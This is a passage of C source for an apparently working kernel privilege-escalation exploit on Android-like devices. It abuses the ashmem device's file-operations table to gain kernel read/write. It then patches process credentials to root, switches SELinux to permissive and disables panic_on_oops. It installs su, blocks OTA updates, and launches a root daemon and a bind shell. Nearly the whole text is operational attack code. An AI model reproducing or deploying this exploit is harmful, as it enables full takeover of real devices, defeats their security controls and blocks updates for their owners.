             * the idle, k=23 after. Distinguishes "the open itself is lethal"
             * from "GET_SIZE/SET_NAME is lethal". */
            step_hold("GL_POST_OPEN_IDLE_US", 22, "postopen");
            g_krw_step = 23;
        }
        if (getenv("GL_RESTORE_EARLY")) {
            /* The fake table has open=NULL, so an *external* /dev/ashmem open
             * resolves to private_data=&ashmem_misc and then any ioctl/mmap/
             * release treats ashmem_misc as an asma -> corrupts the misc
             * device. Our fd captured f_op at open() time, so repointing the
             * global back at the real table now closes that landmine for every
             * other process while our fd keeps the fake fops. Written 8 bytes
             * (fops + list.next) so the trailing NUL lands on list.prev. */
            uint32_t pair[2] = { ASHMEM_FOPS, 0xc1179968u };
            errno = 0;
            ssize_t rr = kernel_write_data(afd, ASHMEM_MISC_FOPS, pair, sizeof(pair));
            g_global_fops_restored = 1;
            netlog("m restore-early ret=%zd errno=%d", rr, errno);
        }
        if (!getenv("GL_NO_LRU_PREZERO")) {
            /* Defuse the shrinker BEFORE the first read blob can clear
             * scan_objects.  The write blob keeps scan_objects valid, so this
             * SET_NAME+write is safe even while lru_count>0; afterwards
             * count_objects returns 0 and the read blob's +0x2c=0 is inert. */
            uint32_t lru_zero = 0;
            errno = 0;
            ssize_t lz = kernel_write_data(afd, 0xc125a468u, &lru_zero, sizeof(lru_zero));
            netlog("m lru prezero ret=%zd errno=%d", lz, errno);
        }
        g_krw_pos = 0;
        check = 0;
        errno = 0;
        netlog("m pre-gsz fd=%d cpu=%d", afd, sched_getcpu());
        long gsz = -1;
        int gse = 0;
        if (!getenv("GL_NO_GSZ")) {
            gsz = ioctl(afd, ASHMEM_GET_SIZE);
            gse = errno;
        }
        netlog("m post-io gsz=%ld ge=%d", gsz, gse);
        netlog("m gsz=%ld ge=%d fd=%d", gsz, gse, afd);
        int probe_ok = kernel_read_u32(afd, g_fake_fops + g_profile.fops_read_off, &check) &&
                       check == CONFIGFS_READ_FILE;
        netlog("m probe ok=%d v=%08x errno=%d", probe_ok, check, errno);
        if (probe_ok)
            break;
        dprintf(2, "[diag] ashmem fd %d unusable value=%08x errno=%d\n", afd, check, errno);
        if (!g_no_sync)
            fsync(2);
    }
    if (getenv("GL_OPEN_ONLY"))
        return 0;
probe_done:
    ;
    if (afd < 0) {
        dprintf(2, "[-] ashmem open failed errno=%d\n", errno);
        return 5;
    }
    if (check != CONFIGFS_READ_FILE) {
        dprintf(2, "[-] preloaded read slot failed value=%08x errno=%d opened=%d\n", check, errno,
                opened);
        if (!g_no_sync)
            fsync(2);
        if (gated) {
            /* Cannot tell a clean miss from a hit whose blob probe failed.
             * Only a real redirect may be held (its fops page must stay). */
            int m = find_fake_fops_word(GL_FOPS_ERASE_MARKER_OFF, g_write_target);
            if (m < 0)
                m = find_fake_fops_word(GL_FOPS_ERASE_MARKER_OFF, g_write_target | 1u);
            dlog("hit-gate: probe failed marker slot=%d", m);
            netlog("m scan done hit=%d fake_fops=%08x", m, g_fake_fops);
            if (m >= 0)
                g_hit_ok = 1;
        }
        retry_or_hold();
    }
krw_ready:
    ;
    if (gated)
        g_hit_ok = 1;
    dprintf(2, "[krw] arbitrary read + zero-write active; read=%08x\n", check);
    dlog("krw active read=%08x", check);
    netlog("krw check=%08x", check);
    /* Defuse the ashmem shrinker for the whole KRW window.  count_objects is
     * ashmem_shrink_count(), which just returns lru_count; zero it and
     * do_shrink_slab() bails out at freeable==0, so the scan_objects slot
     * (which our read blob must zero at +0x2c) is never dereferenced. */
    if (!getenv("GL_NO_LRU_ZERO")) {
        uint32_t lru_zero = 0;
        errno = 0;
        ssize_t lz = kernel_write_data(afd, 0xc125a468u, &lru_zero, sizeof(lru_zero));
        dprintf(2, "[krw] lru_count zeroed ret=%zd errno=%d\n", lz, errno);
        netlog("lru zero ret=%zd errno=%d", lz, errno);
    }
    /* The hijacked global is a landmine: any other process that opens
     * /dev/ashmem while it is installed gets our fake table (whose .llseek was
     * clobbered by the erase). Our own fd captured f_op at open() time, so we
     * can put the real table back and keep using the fd. */
    if (!getenv("GL_NO_RESTORE_FOPS") && !g_global_fops_restored) {
        /* Write fops AND list.next together: kernel_write_data() NULs
         * target[len], so a 4-byte write would zero list.next (+0x0c) and
         * break misc_open()'s walk for every other device. */
        uint32_t pair[2] = { ASHMEM_FOPS, 0xc1179968u };
        errno = 0;
        ssize_t rr = kernel_write_data(afd, ASHMEM_MISC_FOPS, pair, sizeof(pair));
        g_global_fops_restored = 1;
        dlog("restore fops=%08x ret=%zd errno=%d", ASHMEM_FOPS, rr, errno);
        dprintf(2, "[krw] restored ashmem_misc.fops=%08x ret=%zd errno=%d\n", ASHMEM_FOPS, rr,
                errno);
        netlog("restore ret=%zd errno=%d", rr, errno);
    }
    if (getenv("GL_HOLD3")) {
        dlog("HOLD3: KRW active, pausing before validation/root");
        dprintf(2, "[krw] HOLD3 pause (GL_HOLD3)\n");
        fsync(2);
        for (;;)
            pause();
    }

    if (!validate_runtime_profile(afd)) {
        dprintf(2, "[-] loaded profile failed runtime validation; holding reclaim\n");
        netlog("validate FAIL");
        fsync(2);
        retry_or_hold();
    }
    netlog("validate ok");

    if (root_listener < 0 && !prepare_root_listener()) {
        dprintf(2, "[-] command listener unavailable; holding reclaim\n");
        netlog("listener FAIL");
        retry_or_hold();
    }
    netlog("listener ok");

    uint32_t current_task = find_current_task(afd);
    if (!current_task) {
        dprintf(2, "[-] current task tail lookup failed; holding reclaim\n");
        netlog("walk FAIL");
        fsync(2);
        retry_or_hold();
    }
    netlog("task=%08x", current_task);
    if (!patch_current_credentials(afd, current_task)) {
        dprintf(2, "[-] credential patch failed for task=%08x\n", current_task);
        netlog("patch FAIL task=%08x", current_task);
        retry_or_hold();
    }
    netlog("patched uid=%d euid=%d", getuid(), geteuid());
    g_no_sync = 0;
    dprintf(2, "[root] uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid());
    dlog("root uid=%d euid=%d gid=%d", getuid(), geteuid(), getgid());
    netlog("ROOT uid=%d euid=%d gid=%d", getuid(), geteuid(), getgid());
    if (getuid() != 0 || geteuid() != 0)
        return 3;

    if (getenv("GL_SNAP")) {
        snap_dump(afd, INIT_TASK, 0x200, "inittask");
        snap_dump(afd, ASHMEM_MISC_FOPS - 8u, 0x80, "ashmem");
    }

    /* SELinux first: /dev/kmsg is 0600 root, but the domain is still denied
     * while enforcing, so the capture child would get EACCES even as uid 0. */
    if (g_profile.selinux_enforcing && !getenv("GL_SKIP_PERMISSIVE")) {
        netlog("permissive enter");
        int perm_ok = kernel_set_permissive(afd, current_task);
        uint8_t pst[4] = {0};
        kernel_read_once(afd, g_profile.selinux_enforcing, pst, sizeof(pst));
        netlog("permissive done ok=%d raw=%02x %02x %02x %02x sysfs_permissive=%d", perm_ok, pst[0],
               pst[1], pst[2], pst[3], selinux_is_permissive());
    }

    /* panic_on_oops=1 turns any oops into panic() -> smp_send_stop() -> MSTAR
     * WDT reset, which stops every other CPU before a log reader can run.
     * Clearing it lets the oops handler kill only the faulting task, so the
     * rolling kmsg child can persist the trace before the WDT (if any). */
    if (!getenv("GL_KEEP_PANIC_OOPS")) {
        int pf = open("/proc/sys/kernel/panic_on_oops", O_WRONLY | O_CLOEXEC);
        if (pf >= 0) {
            (void)!write(pf, "0\n", 2);
            close(pf);
            netlog("panic_on_oops=0");
        } else {
            netlog("panic_on_oops write FAIL errno=%d", errno);
        }
    }
    if (getenv("GL_DROP_CACHES")) {
        int df = open("/proc/sys/vm/drop_caches", O_WRONLY | O_CLOEXEC);
        if (df >= 0) {
            (void)!write(df, "3\n", 2);
            close(df);
            netlog("drop_caches done");
        } else {
            netlog("drop_caches FAIL errno=%d", errno);
        }
    }
    if (getenv("GL_KALLSYMS")) {
        pid_t ksp = fork();
        if (ksp == 0)
            kallsyms_dump_child();
        netlog("kallsyms child pid=%d", (int)ksp);
    }
    log_meminfo();

    /* Start the crash log first: everything after this point runs while the
     * box is still alive, and this child is what survives the reset. */
    if (getenv("GL_KMSG")) {
        pid_t kp = fork();
        if (kp == 0)
            kmsg_capture_child();
        netlog("kmsg child pid=%d", (int)kp);
    }

    if (getenv("GL_SKIP_INSTALL_SU")) {
        netlog("skip install_su");
    } else {
        install_su(afd);
        netlog("install_su done");
    }

    pid_t daemon = fork();
    if (daemon < 0) {
        perror("fork daemon");
        return 4;
    }
    if (daemon == 0) {
        setsid();
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
        }
        root_server();
        _exit(0);
    }
    dprintf(2, "[ROOT] uid=0 daemon pid=%d socket=@%s\n", daemon, ROOT_SOCK_NAME);

    pid_t pc = fork();
    if (pc == 0) {
        netlog("pc start");
        if (!getenv("GL_SKIP_MOUNT_SU")) {
            netlog("pc mount enter");
            mount_su_all();
            netlog("pc mount done");
        }
        if (!getenv("GL_SKIP_OTA")) {
            netlog("pc ota enter");
            disable_ota();
            netlog("pc ota done");
        }
        if (g_exec_script)
            run_root_script(g_exec_script);
        netlog("pc exit");
        _exit(0);
    }
    (void)pc;
    netlog("pc pid=%d", (int)pc);

    pid_t bs = fork();
    if (bs == 0) {
        setsid();
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
            if (dn > 2)
                close(dn);
        }
        bind_shell_server();
        _exit(0);
    }
    (void)bs;
    dprintf(2, "[bind] shell pid=%d: netcat 127.0.0.1:%d, launcher-manager 127.0.0.1:%d\n", bs,
            BIND_SHELL_PORT, LM_SHELL_PORT);

    for (;;)
        sleep(3600);
}
